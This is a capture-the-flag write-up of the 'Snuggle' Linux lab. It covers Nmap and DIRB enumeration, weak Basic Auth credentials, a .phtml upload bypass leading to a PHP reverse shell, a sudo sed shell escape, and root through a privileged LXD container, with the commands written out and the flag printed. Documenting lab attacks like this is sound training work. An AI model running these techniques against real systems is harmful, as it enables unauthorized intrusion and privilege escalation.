# SNUGGLE – Cybersecurity Lab

##  Overview

Snuggle is a hands-on Linux penetration testing lab focused on network enumeration, web application analysis, HTTP Basic Authentication testing, unrestricted file upload vulnerabilities, PHP reverse shell exploitation, Linux privilege enumeration, sudo permission misconfiguration, and privilege escalation through LXD container abuse.

The objective was to identify exposed services, discover hidden web directories, access the application's administration area using weak HTTP Basic Authentication credentials, bypass file upload restrictions using the `.phtml` extension, obtain a reverse shell as the low-privileged `www-data` user, exploit a misconfigured sudo permission to gain access as `john`, identify LXD group membership, investigate privileged container configurations, access the host filesystem through an LXD container, and obtain root access.

##  Objectives

- Identify open ports and running services.
- Perform network enumeration using Nmap.
- Enumerate web directories using DIRB.
- Identify HTTP Basic Authentication.
- Discover weak authentication credentials.
- Access the web application's administration area.
- Investigate file upload functionality.
- Identify file extension restrictions.
- Bypass PHP upload restrictions using the `.phtml` extension.
- Upload a PHP reverse shell.
- Establish a reverse shell connection.
- Obtain initial access as the `www-data` user.
- Upgrade the reverse shell to an interactive TTY.
- Enumerate sudo permissions.
- Identify the misconfigured sudo permission for Sed.
- Exploit Sed to obtain access as the `john` user.
- Enumerate Linux group memberships.
- Identify LXD group membership.
- Enumerate existing LXD containers.
- Investigate privileged container configurations.
- Identify the host root filesystem mounted inside a container.
- Obtain root access through LXD container execution.
- Retrieve the final flag.

##  Lab Information

| Detail | Information |
|---|---|
| Machine Name | Snuggle |
| Hostname | Snuggle |
| Target IP | 10.0.0.169 |
| Operating System | Linux |
| Kernel Version | 4.15.0-194-generic |
| Domain | N/A |
| Initial Credentials | john |
| ICMP Response | Yes |
| Firewall | Yes |
| SSH Port | 22 |
| HTTP Port | 80 |
| Web Server | Apache 2.4.29 |
| Web Application | HTTP Basic Authentication Protected Admin Area |
| Initial Access | PHP Reverse Shell |
| Initial User | www-data |
| Authentication Credentials | admin:admin123 |
| Shell Upgrade | Python TTY |
| Lateral Privilege Escalation | Sudo Sed |
| Intermediate User | john |
| Group Membership | lxd |
| Container Name | ignite |
| Additional Container | rested-lioness |
| Container Runtime | LXD |
| Privileged Container | Yes |
| Host Filesystem Mount | /mnt/root |
| Final Access | Root |
| Final Flag | 0d6a59b46437df70ab6c2b9b3bef717f |

##  Tools Used

- Nmap – Network and port scanning
- DIRB – Web directory enumeration
- Browser – Web application analysis
- HTTP Basic Authentication – Authentication testing
- PHP Reverse Shell – Remote shell access
- Netcat – Reverse shell listener
- Python – Interactive TTY upgrade
- Linux Commands – System and user enumeration
- sudo -l – Sudo permission enumeration
- Sed – Sudo misconfiguration analysis
- find – SUID binary enumeration
- groups – Linux group enumeration
- LXC – Container enumeration and management
- LXD – Linux container management
- Linux Shell – Privilege escalation and post-exploitation

##  Methodology

### 1. Network Enumeration – Nmap

Started with an Nmap scan against the target to identify open ports and running services.

nmap 10.0.0.169 -p-

<img width="1004" height="366" alt="Screenshot 2026-11-19 201901" src="https://github.com/user-attachments/assets/1113ee2f-c0c6-43f0-b9b6-f84019ee4044" />

The scan identified two open TCP ports:

| Port | Service |
|---|---|
| 22 | SSH |
| 80 | HTTP |

Important findings:

- SSH was accessible on port 22.
- HTTP was accessible on port 80.
- The web server was selected for further enumeration.

### 2. Web Directory Enumeration – DIRB

Performed directory enumeration against the web application to identify hidden directories and files.

dirb http://10.0.0.169

<img width="1492" height="830" alt="Screenshot 2026-11-19 204637" src="https://github.com/user-attachments/assets/aed8637a-6d17-4b51-b1ad-71f98086ff5a" />

The scan identified three important paths:

| Path | Description |
|---|---|
| /assets | Protected application directory |
| /index.html | Main webpage |
| /server-status | Apache server status endpoint |

The `/assets` directory was selected for further investigation because it required authentication.

### 3. HTTP Basic Authentication Testing

Accessed the following directory through the browser:

http://10.0.0.169/assets/

<img width="1166" height="331" alt="WhatsApp Image 2026-11-23 at 4 31 33 PM" src="https://github.com/user-attachments/assets/9e975d4e-d1ed-4eb8-8e28-7ba55b741750" />

The server displayed an HTTP Basic Authentication login prompt.

Tested the default credentials:

Username: admin
Password: admin123

Finding:

- Authentication was successful.
- Access to the application's administration area was obtained.
- The admin area contained a file upload functionality.

The file upload feature was selected for further investigation.

### 4. Web Application File Upload Analysis

Inspected the file upload functionality available inside the administration area.

<img width="2560" height="1600" alt="Screenshot 2026-11-19 201959" src="https://github.com/user-attachments/assets/8bc19a39-b679-4f14-aee4-3d74a49d9edd" />

Finding:

- The application provided a file upload form.
- The `.php` extension was blocked.
- The upload functionality did not properly restrict alternative executable PHP extensions.

The `.phtml` extension was used instead to upload a PHP reverse shell.

This demonstrated an insufficient file upload validation mechanism.

### 5. File Upload Restriction Bypass – PHTML

Prepared a PHP reverse shell and changed its extension to:

php-reverse-shell.phtml

Uploaded the file through the application's administration interface.

The uploaded files were accessible under:

/assets/uploads/

<img width="1060" height="800" alt="Screenshot 2026-11-19 202022" src="https://github.com/user-attachments/assets/b417ed6e-b1e0-40ad-82f6-8c0f63a97cb4" />

The directory listing revealed several files, including:

D3falt_shell.exe
cat.phtml
hi.phtml
php-reverse-shell.phtml

Finding:

- The `.phtml` file was successfully uploaded.
- The application did not adequately validate alternative PHP extensions.
- The uploaded PHP reverse shell was accessible through the web server.

### 6. Reverse Shell Listener – Netcat

Started a Netcat listener on the attacking machine to receive the reverse connection.

nc -lvnp 1234

<img width="1678" height="590" alt="Screenshot 2026-11-19 202105" src="https://github.com/user-attachments/assets/8621983a-bab9-4253-baef-d3886f5bc598" />

Listener information:

| Parameter | Value |
|---|---|
| Tool | Netcat |
| Attacker IP | 10.0.0.63 |
| Listening Port | 1234 |

The listener was started before accessing the uploaded reverse shell.

### 7. PHP Reverse Shell Execution

Accessed the uploaded reverse shell through the browser:

http://10.0.0.169/assets/uploads/php-reverse-shell.phtml

The PHP reverse shell executed on the target web server and initiated a connection back to the attacking machine.

Finding:

- The reverse connection was successfully established.
- A remote shell was obtained.
- The initial shell was running under the `www-data` account.

Verified the current user:

whoami

Output:

www-data

This confirmed successful initial access to the target machine.

### 8. Interactive Shell Upgrade – Python TTY

The initial reverse shell was not fully interactive.

Used Python to upgrade the shell to a more interactive Bash environment.

python3 -c 'import pty; pty.spawn("/bin/bash")'

<img width="1430" height="562" alt="Screenshot 2026-11-19 202240" src="https://github.com/user-attachments/assets/bfc8254d-78be-4b0f-8601-91dffdfb08d8" />

Finding:

- Successfully upgraded the reverse shell.
- Obtained a more interactive terminal.
- Continued Linux privilege enumeration.

### 9. Linux Privilege Enumeration – Sudo

Investigated the sudo permissions available to the `www-data` user.

Executed:

sudo -l

Finding:

The sudo configuration allowed `www-data` to execute the Sed binary as the `john` user without requiring a password.

The important permission was:

(john) NOPASSWD: /bin/sed

This represented a privilege escalation opportunity because Sed supports command execution functionality.

### 10. Privilege Escalation – Sed

Abused the misconfigured sudo permission to execute a shell as the `john` user.

Executed:

sudo -u john /bin/sed -n '1e exec /bin/sh 1>&0' /etc/hosts

Explanation:

- `sudo -u john` executes the command as the john user.
- `/bin/sed` invokes the permitted Sed binary.
- The Sed expression executes a shell command.
- `/bin/sh` starts an interactive shell.

Verified the current user:

whoami

Output:

john

Finding:

- Successfully bypassed the restricted privilege boundary.
- Obtained shell access as the `john` user.
- Identified a new privilege escalation opportunity.

### 11. LXD Group Enumeration

Investigated the group memberships of the `john` user.

Executed:

groups

<img width="708" height="176" alt="Screenshot 2026-11-19 202325" src="https://github.com/user-attachments/assets/c7859c63-47a2-4c71-a055-9084e7ebbe59" />

Output:

john lxd

Finding:

The `john` account was a member of the `lxd` group.

LXD group membership can provide a privilege escalation opportunity when users have access to privileged containers or insecure container configurations.

Further investigation was performed against the existing LXD containers.

### 12. LXD Container Enumeration

Listed the available LXD containers:

lxc list

<img width="1922" height="988" alt="Screenshot 2026-11-19 202600" src="https://github.com/user-attachments/assets/45c224ea-f060-406b-b96e-7e556a0697be" />

Finding:

Two existing containers were identified:

| Container Name | Status |
|---|---|
| ignite | RUNNING |
| rested-lioness | RUNNING |

The `ignite` container was selected for configuration analysis.

### 13. LXD Container Configuration Analysis

Inspected the configuration of the `ignite` container.

Executed:

lxc config show ignite

Finding:

The container configuration revealed two important security misconfigurations:

**1. Privileged Container Enabled**

security.privileged: "true"

This indicated that the container was running in privileged mode.

**2. Host Root Filesystem Mounted**

The configuration showed that the host's root filesystem was mounted inside the container:

Source: /
Path: /mnt/root

This meant that the container had access to the host filesystem through `/mnt/root`.

The combination of privileged container execution and the host filesystem mount created a direct path to host-level root access.

### 14. Host Filesystem Enumeration Through LXD

Used the existing `ignite` container to inspect the mounted host filesystem.

Executed:

lxc exec ignite -- ls -la /mnt/root

<img width="1716" height="1078" alt="Screenshot 2026-11-19 202746" src="https://github.com/user-attachments/assets/48888073-8444-4ab8-8632-50427d40586f" />

The command successfully listed the host root filesystem.

Further verified the container's identity:

lxc exec ignite -- id

The output confirmed root-level identity inside the container.

Identified the target hostname:

lxc exec ignite -- cat /mnt/root/etc/hostname

Output:

Snuggle

Finding:

- Successfully accessed the host filesystem.
- Confirmed the container was running in privileged mode.
- Identified the host filesystem mounted at `/mnt/root`.

### 15. Root Access Through LXD

Started an interactive shell inside the existing privileged container.

Executed:

lxc exec ignite -- /bin/sh

<img width="726" height="194" alt="Screenshot 2026-11-19 202820" src="https://github.com/user-attachments/assets/2a5dc0c5-753b-41b4-bc72-0c4bb5c3a85a" />

Verified the current user:

whoami

Output:

root

Finding:

- Successfully obtained root-level shell access.
- The privileged container configuration allowed access to the host root filesystem.
- No separate kernel exploit was required.

The LXD configuration resulted in complete compromise of the host system.

## POST-EXPLOITATION

### 16. Final Flag Discovery

After obtaining root access through the mounted host filesystem, navigated to the host root user's directory.

cd /mnt/root/root

Listed the available files:

ls

Discovered:

flag.txt

Read the final flag:

cat flag.txt

<img width="936" height="368" alt="Screenshot 2026-11-19 183204" src="https://github.com/user-attachments/assets/193ecc3f-014a-4100-88ff-649306fc16d0" />

**Final Flag:**

0d6a59b46437df70ab6c2b9b3bef717f

The final flag was successfully retrieved.

## Key Skills Demonstrated

- Network Enumeration
- Nmap Port Scanning
- Web Application Enumeration
- DIRB Directory Scanning
- HTTP Basic Authentication
- Credential Discovery
- Web Application File Upload Analysis
- File Extension Restriction Bypass
- PHTML File Upload
- PHP Reverse Shell
- Netcat Listener Configuration
- Reverse Shell Establishment
- Linux User Enumeration
- Python TTY Upgrade
- Sudo Permission Enumeration
- Sed Command Analysis
- Linux Privilege Escalation
- User Context Switching
- Linux Group Enumeration
- LXD Group Analysis
- LXC Container Enumeration
- LXD Configuration Analysis
- Privileged Container Analysis
- Host Filesystem Mount Analysis
- Container-Based Privilege Escalation
- Root Access Verification
- Post-Exploitation
- Security Documentation

##  Security Findings

| Finding | Security Impact |
|---|---|
| Weak HTTP Basic Authentication credentials | May allow unauthorized access to the administration area. |
| Insufficient file upload validation | Allows potentially executable PHP files to be uploaded. |
| PHP extension restriction bypass | Alternative executable extensions may bypass upload filters. |
| Unrestricted access to uploaded files | May allow uploaded scripts to be executed remotely. |
| Sudo permission misconfiguration for Sed | Allows privilege escalation from www-data to john. |
| Unrestricted LXD group membership | May provide access to privileged container management. |
| Privileged LXD container | Can increase the risk of host-level compromise. |
| Host root filesystem mounted inside container | Exposes sensitive host files and directories. |
| Insecure container configuration | Can allow complete host compromise. |
